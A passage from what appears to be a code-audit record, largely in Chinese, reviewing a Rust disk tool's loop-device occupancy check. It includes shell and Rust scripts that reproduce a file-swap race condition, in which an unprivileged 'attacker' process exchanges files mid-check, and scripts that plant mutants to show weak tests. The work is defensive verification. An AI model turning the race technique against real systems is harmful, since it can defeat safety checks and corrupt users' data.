\"$T2\" 101\nrun_one s0_t4 \"$T4\" 101\nrun_one s0_tc \"$TC\" 0\n\npython3 - \"$WORK/src/src/platform/linux/occupancy.rs\" <<'PYEOF' || exit 96\nfrom pathlib import Path\nimport sys\np = Path(sys.argv[1]); s = p.read_text()\nold = \"let trimmed = backing.trim_end_matches('\\\\n');\"\nnew = \"let trimmed = backing.strip_suffix('\\\\n').unwrap_or(&backing);\"\nassert s.count(old) == 1\np.write_text(s.replace(old, new))\nPYEOF\n\necho '=== STAGE 1: only strip_suffix(one newline) ==='\nrun_one s1_t1 \"$T1\" 0\nrun_one s1_t2 \"$T2\" 101\nrun_one s1_t4 \"$T4\" 101\n\npython3 - \"$WORK/src/src/platform/linux/occupancy.rs\" <<'PYEOF' || exit 97\nfrom pathlib import Path\nimport sys\np = Path(sys.argv[1]); s = p.read_text()\nold = \"observe_backing_path_identity(std::path::Path::new(trimmed))\"\nnew = \"{ let _ = &trimmed; UnopenableLoopBacking::IdentityUnresolved }\"\nassert s.count(old) == 1\np.write_text(s.replace(old, new))\nPYEOF\n\necho '=== STAGE 2: non-empty sysfs path fallback conservative (IdentityUnresolved -> Unknown), keep empty Unbound ==='\nrun_one s2_t1 \"$T1\" 0\nrun_one s2_t2 \"$T2\" 0\nrun_one s2_t4 \"$T4\" 0\nrun_one s2_tc \"$TC\" 0\necho 'ALL_STAGES_EXPECTED_RESULTS_CONFIRMED'\n"},{"path":"run_third_owner_barrier_repro.sh","content":"#!/usr/bin/env bash\n# Deterministic cross-process FIFO barrier repro for third-party directory-owner swap window.\nset -u\nSRC_ROOT=\"${1:-/workspace}\"\nWORK=\"$(mktemp -d /tmp/diskedit-f3-verify.XXXXXX)\"\nRUN_DIR=\"/opt/diskedit-f3-barrier-$$\"\nif [ -e \"$RUN_DIR\" ]; then\n  echo \"refusing pre-existing $RUN_DIR\" >&2\n  exit 98\nfi\ncleanup() { rm -rf \"$WORK\" \"$RUN_DIR\"; }\ntrap cleanup EXIT\nmkdir -p \"$WORK/src\"\ntar -C \"$SRC_ROOT\" --exclude='./.git' --exclude='./target' --exclude='./Cargo.lock' --exclude='./tmp' -cf - . | tar -C \"$WORK/src\" -xf - || exit 90\n[ ! -f \"$SRC_ROOT/Cargo.lock\" ] || cp \"$SRC_ROOT/Cargo.lock\" \"$WORK/src/Cargo.lock\"\ncat >> \"$WORK/src/src/platform/linux/occupancy.rs\" <<'RS_EOF'\n\n\n#[cfg(test)]\nmod f3_det_repro {\n    use super::*;\n    use std::ffi::CString;\n    use std::io::{Read, Write};\n    use std::os::unix::ffi::OsStrExt;\n    use std::os::unix::fs::PermissionsExt;\n    use std::fs::OpenOptions;\n    use std::process::{Command, Stdio};\n\n    fn drop_ids(uid: u32, gid: u32) {\n        unsafe {\n            assert_eq!(libc::setgroups(0, std::ptr::null()), 0);\n            assert_eq!(libc::setresgid(gid, gid, gid), 0);\n            assert_eq!(libc::setresuid(uid, uid, uid), 0);\n            assert_eq!(libc::geteuid(), uid);\n        }\n    }\n\n    #[test]\n    fn f3_deterministic_third_party_owner_window() {\n        let role = std::env::var(\"F3_ROLE\").unwrap_or_default();\n        let base = std::path::PathBuf::from(std::env::var(\"F3_BASE\").unwrap());\n        let d = base.join(\"d\");\n        if role == \"attacker\" {\n            drop_ids(500, 500);\n            let mut req = OpenOptions::new().read(true).write(true).open(base.join(\"req.fifo\")).unwrap();\n            let mut ack = OpenOptions::new().read(true).write(true).open(base.join(\"ack.fifo\")).unwrap();\n            let mut b = [0u8; 1];\n            req.read_exact(&mut b).unwrap();\n            let dirfd = unsafe { libc::open(CString::new(d.as_os_str().as_bytes()).unwrap().as_ptr(), libc::O_RDONLY | libc::O_DIRECTORY) };\n            assert!(dirfd >= 0);\n            let c1 = CString::new(\"img\").unwrap();\n            let c2 = CString::new(\"other\").unwrap();\n            let rc = unsafe { libc::syscall(libc::SYS_renameat2, dirfd, c1.as_ptr(), dirfd, c2.as_ptr(), libc::RENAME_EXCHANGE) };\n            assert_eq!(rc, 0, \"attacker uid=500 exchange failed\");\n            unsafe { libc::close(dirfd); }\n            ack.write_all(b\"x\").unwrap();\n            ack.flush().unwrap();\n            return;\n        }\n\n        drop_ids(1000, 1000);\n        let sysfs = base.join(\"sys\");\n        let swaps = base.join(\"swaps\");\n        let alias = base.join(\"alias.img\");\n        let t_id = {\n            let m = std::fs::metadata(&alias).unwrap();\n            (m.dev(), m.ino())\n        };\n        let p_str = format!(\"{}/img\", d.display());\n        let p = Path::new(&p_str);\n        let acc = unsafe { libc::access(CString::new(d.as_os_str().as_bytes()).unwrap().as_ptr(), libc::W_OK) };\n        let chain = path_chain_manipulability(p);\n        assert!(acc != 0 && chain == PathReplaceability::NonReplaceable);\n\n        // Control 1: no exchange -> real observe_sysfs_backing sees T at p -> Used.\n        let control = image_occupancy_source(\n            &sysfs, &swaps, OccupancySource::Path(&alias), t_id, false,\n            |_| Err(LoopBackingError::NodeUnopenable(io::Error::from_raw_os_error(libc::EACCES))),\n            |name| observe_sysfs_backing(&sysfs, name),\n        ).unwrap();\n        assert!(matches!(control, Occupancy::Used { .. }), \"control must be Used: {control:?}\");\n\n        // Exchange window: exact read_to_string from production path, deterministic barrier with\n        // distinct uid=500 process, then exact trim + real observe_backing_path_identity.\n        let occ = image_occupancy_source(\n            &sysfs, &swaps, OccupancySource::Path(&alias), t_id, false,\n            |_| Err(LoopBackingError::NodeUnopenable(io::Error::from_raw_os_error(libc::EACCES))),\n            |_name| {\n                let mut req = OpenOptions::new().read(true).write(true).open(base.join(\"req.fifo\")).unwrap();\n                let mut ack = OpenOptions::new().read(true).write(true).open(base.join(\"ack.fifo\")).unwrap();\n                let raw = std::fs::read_to_string(sysfs.join(\"block/loop5/loop/backing_file\")).unwrap();\n                req.write_all(b\"r\").unwrap();\n                req.flush().unwrap();\n                let mut b = [0u8; 1];\n                ack.read_exact(&mut b).unwrap();\n                let trimmed = raw.trim_end_matches('\\n');\n                observe_backing_path_identity(Path::new(trimmed))\n            },\n        ).unwrap();\n        println!(\"F3_DETERMINISTIC euid=1000 dir_uid=500 access_W_OK_ret={acc} chain={chain:?} control_no_exchange={control:?} after_barrier_exchange={occ:?}\");\n        assert!(!matches!(occ, Occupancy::Idle), \"SAFETY_VIOLATION: still-bound loop target reported Idle\");\n    }\n\n    #[test]\n    fn f3_outer_launcher() {\n        if std::env::var(\"F3_ROLE\").is_ok() { return; }\n        let base = std::path::PathBuf::from(std::env::var(\"F3_RUN_DIR\").unwrap());\n        let _ = std::fs::remove_dir_all(&base);\n        std::fs::create_dir(&base).unwrap();\n        std::fs::set_permissions(&base, std::fs::Permissions::from_mode(0o755)).unwrap();\n        let d = base.join(\"d\");\n        std::fs::create_dir(&d).unwrap();\n        let cd = CString::new(d.as_os_str().as_bytes()).unwrap();\n        assert_eq!(unsafe { libc::chown(cd.as_ptr(), 500, 500) }, 0);\n        assert_eq!(unsafe { libc::chmod(cd.as_ptr(), 0o755) }, 0);\n        for (name, byte) in [(\"img\", 0u8), (\"other\", 0x55u8)] {\n            let p = d.join(name);\n            let mut f = std::fs::File::create(&p).unwrap();\n            std::io::Write::write_all(&mut f, &vec![byte; 1024 * 1024]).unwrap();\n            std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o644)).unwrap();\n        }\n        std::fs::hard_link(d.join(\"img\"), base.join(\"alias.img\")).unwrap();\n        let sys_loop = base.join(\"sys/block/loop5/loop\");\n        std::fs::create_dir_all(&sys_loop).unwrap();\n        std::fs::write(sys_loop.join(\"backing_file\"), format!(\"{}/img\\n\", d.display())).unwrap();\n        std::fs::write(base.join(\"swaps\"), b\"Filename Type Size Used Priority\\n\").unwrap();\n        for f in [\"req.fifo\", \"ack.fifo\"] {\n            let fp = base.join(f);\n            let cfp = CString::new(fp.as_os_str().as_bytes()).unwrap();\n            assert_eq!(unsafe { libc::mkfifo(cfp.as_ptr(), 0o666) }, 0);\n            std::fs::set_permissions(&fp, std::fs::Permissions::from_mode(0o666)).unwrap();\n        }\n\n        let exe = std::env::current_exe().unwrap();\n        let spawn_role = |role: &str| -> std::process::Child {\n            Command::new(&exe)\n                .arg(\"--exact\").arg(\"platform::linux::occupancy::f3_det_repro::f3_deterministic_third_party_owner_window\")\n                .arg(\"--test-threads=1\").arg(\"--nocapture\")\n                .env(\"F3_ROLE\", role).env(\"F3_BASE\", &base)\n                .stdout(Stdio::piped()).stderr(Stdio::piped())\n                .spawn().unwrap()\n        };\n\n        let att = spawn_role(\"attacker\");\n        let vic = spawn_role(\"victim\");\n        let vout = vic.wait_with_output().unwrap();\n        let aout = att.wait_with_output().unwrap();\n        let _ = std::fs::remove_dir_all(&base);\n        println!(\"ATTACKER_EXIT={} VICTIM_EXIT={}\", aout.status, vout.status);\n        println!(\"VICTIM_STDOUT:\\n{}\", String::from_utf8_lossy(&vout.stdout));\n        println!(\"VICTIM_STDERR:\\n{}\", String::from_utf8_lossy(&vout.stderr));\n        assert!(aout.status.success(), \"attacker failed\");\n        assert!(vout.status.success(), \"victim safety test failed (expected RED before fix)\");\n    }\n}\n\nRS_EOF\n\nexport CARGO_TARGET_DIR=\"$WORK/target\"\ncd \"$WORK/src\" || exit 91\nFILTER='platform::linux::occupancy::f3_det_repro::f3_outer_launcher'\n\nrun_stage() {\n  local label=\"$1\" expect_rc=\"$2\"\n  F3_RUN_DIR=\"$RUN_DIR\" cargo test --offline --lib \"$FILTER\" -- --exact --test-threads=1 --nocapture > \"$WORK/${label}.log\" 2>&1\n  local rc=$?\n  local line\n  line=\"$(grep 'test result:' \"$WORK/${label}.log\" | tail -n 1)\"\n  echo \"STAGE ${label} exit=${rc} expected_exit=${expect_rc} :: ${line}\"\n  grep -E 'F3_DETERMINISTIC|ATTACKER_EXIT=' \"$WORK/${label}.log\" || true\n  if [ \"$rc\" -ne \"$expect_rc\" ]; then\n    cat \"$WORK/${label}.log\"\n    exit 95\n  fi\n}\n\nrun_stage s0_original 101\n\npython3 - \"$WORK/src/src/platform/linux/occupancy.rs\" <<'PYEOF' || exit 96\nfrom pathlib import Path\nimport sys\np = Path(sys.argv[1]); s = p.read_text()\nold = 'libc::access(c_dir.as_ptr(), libc::W_OK)'\nnew = 'libc::faccessat(libc::AT_FDCWD, c_dir.as_ptr(), libc::W_OK, libc::AT_EACCESS)'\nassert s.count(old) == 1\np.write_text(s.replace(old, new))\nPYEOF\nrun_stage s1_at_eaccess_only 101\n\npython3 - \"$WORK/src/src/platform/linux/occupancy.rs\" <<'PYEOF' || exit 97\nfrom pathlib import Path\nimport sys\np = Path(sys.argv[1]); s = p.read_text()\n# Restore original access and ONLY disable non-target fallback identity skip.\nold_a = 'libc::faccessat(libc::AT_FDCWD, c_dir.as_ptr(), libc::W_OK, libc::AT_EACCESS)'\nnew_a = 'libc::access(c_dir.as_ptr(), libc::W_OK)'\nassert s.count(old_a) == 1\ns = s.replace(old_a, new_a)\nold_b = '''                    LoopFallback::Identity(dev, ino) => {\n                        if !same_file_identity(target_identity, (dev, ino)) {\n                            continue;\n                        }\n                    }'''\nnew_b = '''                    LoopFallback::Identity(dev, ino) => {\n                        if !same_file_identity(target_identity, (dev, ino)) {\n                            return Ok(Occupancy::Unknown {\n                                why: format!(\"loop {name} non-empty sysfs fallback identity is not used to exclude target {}\", path.display()),\n                            });\n                        }\n                    }'''\nassert s.count(old_b) == 1\ns = s.replace(old_b, new_b)\np.write_text(s)\nPYEOF\nrun_stage s2_no_non_target_skip 0\necho 'F3_ALL_DETERMINISTIC_STAGES_CONFIRMED'\n"}]}]}
```
### 第 46 条 · claim.revise · claim · C-008
- 更正理由：修正第 2 个存活变异对应测试的基线归因（基线逐字节已存在，非本次新增/调整），并补记独立变异加强结果
- 当时完整旧值：
```json
{"id":"C-008","statement":"事实 → 影响：本次新增/调整的两处测试断言弱于其测试名和文档承诺，经主审在未改生产代码的隔离副本上实际植入变异体并运行 `cargo test --offline --lib occupancy` 证实全绿存活（两次均为 42 passed; 0 failed，exit 0）：\n1) `lstat` 身份复查失守：把 occupancy.rs:534 的 `if lstat_now.file_type().is_symlink() || lstat_now.dev() != dev || lstat_now.ino() != ino {` 改为只查 `is_symlink()`（即完全删除 `lstat` 与句柄 `fstat` 的 dev/ino 一致性比对），测试 `backing_path_identity_opens_regular_file_and_rechecks_path_identity`（1916 行）依然通过——该测试名含 `rechecks_path_identity`，但测试体只调了一次正常路径，从未在 open 与 lstat 间制造身份变化或验证失配拒绝。\n2) `Status` 失败“不查 sysfs”承诺失守：在 `Err(LoopBackingError::Status(error))` 分支（occupancy.rs:696）插入 `let _ = observe_backing(&name);`（读取 sysfs 观测但丢弃结果，返回的 Unknown 文案不变），测试 `loop_status_errors_return_unknown_without_consulting_sysfs`（1746 行）依然通过——该测试只断言返回 `why` 含 loop 名且不含子串 `backing_file`（1770-1773），未对 `observe_backing` 的调用次数设 0 断言（而 `image_occupancy_source` 已有可注入 `observe_backing` 闭包的接缝）。此外 `NonReplaceable` 的真实 `path_chain_manipulability`  syscall 链在默认测试中零覆盖：仓库单测临时目录归当前用户所有，非 root 测试走到 `dir_uid==euid` 短路为 `Replaceable`（root 测试走到 `euid==0`），跳过 `Idle` 测试（1981-2038）通过注入已构造的 `NonReplaceable` 枚举值测纯策略臂，虽有 `observe_calls==1` 防空循环但覆盖不到真实权限采集。次要弱断言包括 `assert_clean_unknown` 只检查 `!why.contains(\"  \")`（1792-1795）不核 Unknown 原因，core 测试 `!reason.phrase().contains(\"C-\")`（loop_backing.rs:211）用魔数子串代替内标识规则。\n影响：测试门禁本身不直接写目标字节（不可逆：不会），但它不能阻止未来补丁撤掉 `lstat` 身份复查或在 ioctl `Status` 失败路径引入 sysfs 读取/回退耦合后仍以全绿通过 CI；而本项目 AGENTS 要求测试钉住真实保证、名字描述行为。归因：本次提交新增/改名这些测试，属本次引入的验证证据缺口。","evidence":[{"type":"read","path":"src/platform/linux/occupancy.rs","line":1771,"quote":"                !why.contains(\"backing_file\"),"},{"type":"read","path":"src/platform/linux/occupancy.rs","line":1792,"quote":"        fn assert_clean_unknown(occ: Occupancy) -> bool {"},{"type":"read","path":"src/platform/linux/occupancy.rs","line":1824,"quote":"        for kind in [io::ErrorKind::NotFound, io::ErrorKind::PermissionDenied] {"},{"type":"read","path":"src/platform/linux/occupancy.rs","line":531,"quote":"    let Ok(lstat_now) = std::fs::symlink_metadata(p) else {\n        return UnopenableLoopBacking::IdentityUnresolved;\n    };\n    if lstat_now.file_type().is_symlink() || lstat_now.dev() != dev || lstat_now.ino() != ino {\n        return UnopenableLoopBacking::IdentityUnresolved;\n    }","end_line":536},{"type":"read","path":"src/platform/linux/occupancy.rs","line":696,"quote":"            Err(LoopBackingError::Status(error)) => {\n                return Ok(Occupancy::Unknown {\n                    why: format!(\n                        \"cannot read loop status of {name} (LOOP_GET_STATUS64 failed: {error}); \\\n                         the loop mapping cannot be proven unrelated to {}\",\n                        path.display()\n                    ),\n                });","end_line":703},{"type":"read","path":"src/platform/linux/occupancy.rs","line":1916,"quote":"    fn backing_path_identity_opens_regular_file_and_rechecks_path_identity() {\n        let root = temporary_root(\"loop-backing-handle-identity\");\n        let file = root.join(\"backing.img\");\n        std::fs::write(&file, vec![0u8; 4096]).expect(\"backing 文件可写\");\n        let meta = std::fs::metadata(&file).expect(\"metadata 可读\");\n        assert_eq!(\n            observe_backing_path_identity(&file),\n            UnopenableLoopBacking::IdentityResolved {\n                dev: meta.dev(),\n                ino: meta.ino(),\n                replaceable: PathReplaceability::Replaceable,\n            }\n        );\n        assert_eq!(\n            path_chain_manipulability(&file),\n            PathReplaceability::Replaceable,\n            \"测试临时目录属于当前 euid，祖先目录链必须判为可操纵\"\n        );\n        assert!(matches!(\n            observe_backing_path_identity(std::path::Path::new(\"relative-backing.img\")),\n            UnopenableLoopBacking::IdentityUnresolved\n        ));\n        std::fs::remove_dir_all(&root).expect(\"清理临时根\");\n    }","end_line":1939},{"type":"read","path":"src/platform/linux/occupancy.rs","line":1995,"quote":"        let probe_with_replaceability = |replaceable| {\n            let observe_calls = Cell::new(0usize);\n            let occupancy = image_occupancy_source(\n                &sysfs,\n                &swaps,\n                OccupancySource::Path(&image),\n                file_identity(&image),\n                false,\n                |_| {\n                    Err(LoopBackingError::NodeUnopenable(io::Error::new(\n                        io::ErrorKind::PermissionDenied,\n                        \"cannot open loop node\",\n                    )))\n                },\n                |_| {\n                    observe_calls.set(observe_calls.get() + 1);\n                    UnopenableLoopBacking::IdentityResolved {\n                        dev: other_meta.dev(),\n                        ino: other_meta.ino(),\n                        replaceable,\n                    }\n                },\n            )\n            .expect(\"占用探测返回 Ok\");\n            assert_eq!(\n                observe_calls.get(),\n                1,\n                \"测试必须真实枚举到 loop9 并调用一次回退观测，否则是空测\"\n            );\n            occupancy","end_line":2024},{"type":"read","path":"crates/core/src/policy/loop_backing.rs","line":204,"quote":"        for reason in [\n            LoopUnknownReason::AttributeUnreadable,\n            LoopUnknownReason::IdentityUnresolved,\n            LoopUnknownReason::PathReplaceable,\n            LoopUnknownReason::ReplaceabilityUnknown,\n        ] {\n            assert!(!reason.phrase().is_empty());\n            assert!(!reason.phrase().contains(\"C-\"));\n        }","end_line":212},{"type":"run","command":"/tmp/diskedit-audit-scaffold/run_test_gate_mutants.sh /workspace","exit":0,"summary":"脚本 exit 0，输出原文：\ntest result: ok. 42 passed; 0 failed; 0 ignored; 0 measured; 763 filtered out; finished in 0.17s\ntest result: ok. 42 passed; 0 failed; 0 ignored; 0 measured; 763 filtered out; finished in 0.17s\nMUTANT_EXITS A=0 B=0"},{"type":"repro","steps":"运行随附自包含脚本：bash run_test_gate_mutants.sh /workspace\n脚本复制对象源到一次性 mktemp 目录并使用独立 CARGO_TARGET_DIR；先在副本 occupancy.rs 中精确替换 534 行条件去掉 dev/ino 比较，跑 `cargo test --offline --lib occupancy`；再从原始文件恢复并只在 `Status` 分支插入 `let _ = observe_backing(&name);`，再跑同一测试集。脚本检查两次退出码都为 0（变异存活）才返回 0，临时目录由 trap 清理。","result":"两次 cargo test 均退出码 0，`test result: ok. 42 passed; 0 failed; ...`；在变异 A 日志中 `backing_path_identity_opens_regular_file_and_rechecks_path_identity ... ok`，在变异 B 日志中 `loop_status_errors_return_unknown_without_consulting_sysfs ... ok`。","expected":"当前（门禁存在缺口）：两个违反测试名/文档承诺的变异体都保持测试全绿、脚本 exit 0。改进测试门禁后：变异 A 应使验证 open/lstat 身份失配拒绝的测试失败，变异 B 应使注入 `observe_backing` 计数闭包并断言调用 0 次的测试失败（两次 cargo test 预期非零退出，包装脚本按‘测试能杀变异’预期判定）。","files":[{"path":"run_test_gate_mutants.sh","content":"#!/usr/bin/env bash\n# Replays two surviving mutants against the occupancy unit suite in isolated temp dirs.\nset -u\nSRC_ROOT=\"${1:-/workspace}\"\nWORK=\"$(mktemp -d /tmp/diskedit-mut-verify.XXXXXX)\"\ncleanup() { rm -rf \"$WORK\"; }\ntrap cleanup EXIT\nmkdir -p \"$WORK/src\"\ntar -C \"$SRC_ROOT\" --exclude='./.git' --exclude='./target' --exclude='./Cargo.lock' --exclude='./tmp' -cf - . | tar -C \"$WORK/src\" -xf - || exit 90\n[ ! -f \"$SRC_ROOT/Cargo.lock\" ] || cp \"$SRC_ROOT/Cargo.lock\" \"$WORK/src/Cargo.lock\"\nexport CARGO_TARGET_DIR=\"$WORK/target\"\ncd \"$WORK/src\" || exit 91\n\npython3 - <<'PYEOF' || exit 92\nfrom pathlib import Path\np = Path('src/platform/linux/occupancy.rs'); s = p.read_text()\nold = 'if lstat_now.file_type().is_symlink() || lstat_now.dev() != dev || lstat_now.ino() != ino {'\nassert s.count(old) == 1\np.write_text(s.replace(old, 'if lstat_now.file_type().is_symlink() {'))\nPYEOF\ncargo test --offline --lib occupancy -- --nocapture > \"$WORK/mutantA.log\" 2>&1\nrcA=$?\n\npython3 - \"$SRC_ROOT\" <<'PYEOF' || exit 93\nfrom pathlib import Path\nimport sys\norig = (Path(sys.argv[1]) / 'src/platform/linux/occupancy.rs').read_text()\np = Path('src/platform/linux/occupancy.rs')\nold = \"\"\"            Err(LoopBackingError::Status(error)) => {\n                return Ok(Occupancy::Unknown {\"\"\"\nassert orig.count(old) == 1\nnew = \"\"\"            Err(LoopBackingError::Status(error)) => {\n                let _ = observe_backing(&name);\n                return Ok(Occupancy::Unknown {\"\"\"\np.write_text(orig.replace(old, new))\nPYEOF\ncargo test --offline --lib occupancy -- --nocapture > \"$WORK/mutantB.log\" 2>&1\nrcB=$?\n\necho \"=== Mutant A (drop lstat dev/ino comparison) ===\"\ngrep 'test result:' \"$WORK/mutantA.log\" | tail -n 1\ngrep -E 'rechecks_path_identity|loop_status_errors_return_unknown' \"$WORK/mutantA.log\" || true\necho \"=== Mutant B (Status branch calls observe_backing, discards result) ===\"\ngrep 'test result:' \"$WORK/mutantB.log\" | tail -n 1\ngrep -E 'rechecks_path_identity|loop_status_errors_return_unknown' \"$WORK/mutantB.log\" || true\necho \"MUTANT_EXITS A=$rcA B=$rcB\"\n[ \"$rcA\" -eq 0 ] && [ \"$rcB\" -eq 0 ]\n"}]}]}
```
### 第 47 条 · claim.revise · claim · C-009
- 更正理由：独立复核实测证伪原 statement 未排除 `(dev,ino)==target` 短路的过宽表述；主审核对 loop_backing.rs:118 源码确认后修订 statement/counter/falsifier，证据锚点保持不变
- 当时完整旧值：
```json
{"id":"C-009","statement":"保证 P：纯策略 `classify_unopenable_loop_backing` 不会把属性不可读、身份未解析或可替换性未知折叠成 `Unbound`/`Identity`：只有显式 `UnopenableLoopBacking::Unbound` 才产生 `LoopFallback::Unbound`；`AttributeUnreadable`、`IdentityUnresolved` 与两种非 NonReplaceable 的不可证明路径均返回 `Unknown`（loop_backing.rs:105-125）。在 adapter 侧，绑定状态下内核 `backing_file` 也不会因换行剥离而变空从而误入 `Unbound`：`d_path` 至少拼出前导 `/`（d_path.c:192-193），`loop_attr_backing_file_show` 再追加一个换行（loop.c:698-700），故只要 `file_path` 成功，字符串至少含非换行字符 `/`；`file_path` 失败则 `read_to_string` 报错映射为 `AttributeUnreadable`。本机 `cargo test -p diskedit-core policy::loop_backing` 6 个测试全过，R1 派生安全测试中非 UTF-8 输入实测返回 `AttributeUnreadable` 且 occupancy 为 `Unknown`。","counter":"最强反方：空文件或内容为单个换行的 `backing_file` 在纯策略/adapter 测试中会产生 `Unbound` 并跳过（occupancy.rs:503-504 测试也断言这一点），若内核在已绑定循环上曾输出空属性则会误跳。核对 `linux-loop.c:691-700` 后可见只有 `lo->lo_backing_file == NULL` 时 `p` 为 NULL（`PTR_ERR(NULL)=0`，返回 0 字节）或 `file_path` 返回至少 `/` 的非空路径；绑定状态 `lo_backing_file` 非 NULL，故该空值不对应已绑定 loop。","falsifier":"若内核在 `lo->lo_backing_file != NULL` 且仍绑定时能返回长度为 0 或仅换行的成功 `backing_file` 读取，或纯策略对 `AttributeUnreadable`/`IdentityUnresolved` 返回 `Unbound` 或 `Identity`，则此结论不成立。"}
```
### 第 48 条 · review.record · review · RV-002
- 更正理由：review.record
- 当时完整旧值：
```json
{"id":"RV-002","kind":"falsification","reviewer":"独立证伪复核代理（独立上下文，标签 falsify-1）+ 主审逐条回源裁决","target_refs":["C-002","C-007","C-008","C-003","C-009"]}
```
### 第 49 条 · claim.record · scope · S-024
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-024","cell":"src/app/execute/preflight.rs:1549-1590 · reprobe 按计划占用范围重探与 LVM 分支","state":"pending"}
```
### 第 50 条 · claim.record · scope · S-025
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-025","cell":"src/app/observe/resize.rs:190-205 · 镜像 PV resize 的 occupancy_for_lvm 选择","state":"pending"}
```
### 第 51 条 · claim.record · scope · S-026
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-026","cell":"src/app/decide/command/resize/mod.rs:482-505 · resize 计划占用快照 OccupancyScope 选择","state":"pending"}
```
### 第 52 条 · claim.record · scope · S-027
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-027","cell":"src/app/decide/admission/usage.rs:190-260 · admit_whole_occupancy 与分区准入分派","state":"pending"}
```
### 第 53 条 · claim.record · scope · S-028
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-028","cell":"src/app/decide/admission/undo.rs:225-255 · undo 回写前整目标与分区占用拒绝","state":"pending"}
```
### 第 54 条 · claim.record · scope · S-029
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-029","cell":"src/app/observe/snapshot.rs:432-449 · capture_recover 恢复现场占用采集","state":"pending"}
```
### 第 55 条 · claim.record · scope · S-030
- 更正理由：claim.record 带入满足分带锚点的直接 read，格进入 seen
- 当时完整旧值：
```json
{"id":"S-030","cell":"src/app/observe/snapshot.rs:168-186 · 镜像分区内容使用事实采集契约","state":"pending"}
```
### 第 56 条 · scope.rebind · scope · S-001
- 更正理由：scope.rebind
- 当时完整旧值：
```json
{"id":"S-001","cell":"crates/core/src/policy/loop_backing.rs:1-80 · 类型、公开入口与维度谓词","state":"seen","basis":"C-009","by":"主审"}
```
### 第 57 条 · scope.rebind · scope · S-014
- 更正理由：scope.rebind
- 当时完整旧值：
```json
{"id":"S-014","cell":"src/platform/linux/occupancy.rs:1766-1830 · 既有测试调整三","state":"seen","basis":"C-008","by":"主审"}
```
### 第 58 条 · scope.rebind · scope · S-016
- 更正理由：scope.rebind
- 当时完整旧值：
```json
{"id":"S-016","cell":"src/platform/linux/occupancy.rs:1896-1960 · 新增回退测试二","state":"seen","basis":"C-021","by":"主审"}
```
### 第 59 条 · scope.rebind · scope · S-018
- 更正理由：scope.rebind
- 当时完整旧值：
```json
{"id":"S-018","cell":"docs/en/internals.md:30-40 · 英文 internals 第35行段落","state":"seen","basis":"C-010","by":"主审"}
```
### 第 60 条 · claim.revise · claim · C-021
- 更正理由：冷读指出仅去 O_NOFOLLOW 仍会被 lstat is_symlink 拦截、FIFO 保留 O_NONBLOCK 不会因阻塞超时失败；修正 falsifier 触发机理并注明普通文件对照的证明范围
- 当时完整旧值：
```json
{"id":"C-021","falsifier":"若去掉 `observe_backing_path_identity` 的 `O_NOFOLLOW`（occupancy.rs:519）或删掉 526-528 行的文件类型检查，末段符号链接测试（1898-1901）或 FIFO 测试（1968-1972）将失败（符号链接跟随会返回 `other` 的 `IdentityResolved`，FIFO 阻塞型打开会改变返回/耗时行为）。","counter":"最强反方：末段 `O_NOFOLLOW` 只保护路径最后一级，不保护中间祖先目录分量中的符号链接（中间分量符号链接由内核 `open` 正常跟随，之后靠 `path_chain_manipulability` 对 `p.ancestors()` 的检查兜底；若跟随到的真实目录链被误判不可操纵，仍受 C-002/C-007 M3/M4 前提影响）。另外 FIFO 测试用 `elapsed < 120ms`（1973-1975 行）对比 writer 固定 sleep 150ms 验证未阻塞，在严重调度饥饿下理论上可能因 wall-clock 停顿出现 flaky，但本次与全量运行均稳定通过。"}
```
### 第 61 条 · claim.revise · claim · C-009
- 更正理由：冷读指出原括注漏掉 allow_dm=true 下 DM-only holders 的 LVM 例外 continue（occupancy.rs:771-772），补齐前提限定
- 当时完整旧值：
```json
{"id":"C-009","statement":"保证 P：纯策略 `classify_unopenable_loop_backing` 只对显式 `UnopenableLoopBacking::Unbound` 产生 `LoopFallback::Unbound`；`AttributeUnreadable` 与 `IdentityUnresolved` 一律返回 `Unknown`；对 `IdentityResolved` 按“目标身份相等”与“异身份”区分——当解析出的 `(dev, ino)` 等于目标 `target` 时无条件返回 `LoopFallback::Identity(target)`（即使 `replaceable` 为 `Replaceable` 或 `Unknown`，见 loop_backing.rs:118-119 的 `||` 短路及 164-179 行单测断言），当 `(dev, ino)` 不等于 `target` 时，`Replaceable` 与 `Unknown` 分别返回 `Unknown(PathReplaceable)` 和 `Unknown(ReplaceabilityUnknown)`，只有 `NonReplaceable` 才返回非目标 `Identity`（105-125 行）。因此，对属性不可读、身份未解析、可替换性未知及可替换路径，均不会产生用于排除 loop 的非目标 `Identity` 或 `Unbound` 跳过（身份等于目标时返回的 `Identity` 是绑定事实，调用方 occupancy.rs:709-712 不会跳过而是继续判占用）。在 adapter 侧，绑定状态下内核 `backing_file` 也不会因换行剥离而变空从而误入 `Unbound`：`d_path` 至少拼出前导 `/`（d_path.c:192-193），`loop_attr_backing_file_show` 再追加一个换行（loop.c:698-700），只要 `file_path` 成功字符串至少含非换行字符 `/`；`file_path` 失败则 sysfs 读取报错映射为 `AttributeUnreadable`（occupancy.rs:493-500）。本机实测 `cargo test --offline -p diskedit-core loop_backing` 6 个测试全过（exit 0），回退测试中非 UTF-8 输入实测返回 `AttributeUnreadable` 且 occupancy 为 `Unknown`。","counter":"最强反方一（独立复核实测指出的表述边界）：若把“可替换性未知绝不返回 Identity”理解成无条件命题，会被 `replaceable=Unknown` 且 `(dev,ino)==target` 返回 `Identity(7,42)` 的反例击穿（复核在 /tmp 副本临时测试实测返回 `Identity(7, 42)`）；本条据此把命题精确限定为“不产生非目标 Identity 或 Unbound 跳过”，目标相等的 `Identity` 在调用方因 `same_file_identity` 为真不会跳过，方向上是保守的。最强反方二：空文件或单个换行的 `backing_file` 在 adapter 会判 `Unbound`（occupancy.rs:503-504），若已绑定 loop 输出空属性则会误跳；核对 `linux-loop.c:691-700` 可见只有 `lo_backing_file == NULL` 才返回 0 字节，绑定态 `lo_backing_file` 非 NULL 且 `d_path` 至少 `/`，故空值不对应正常已绑定 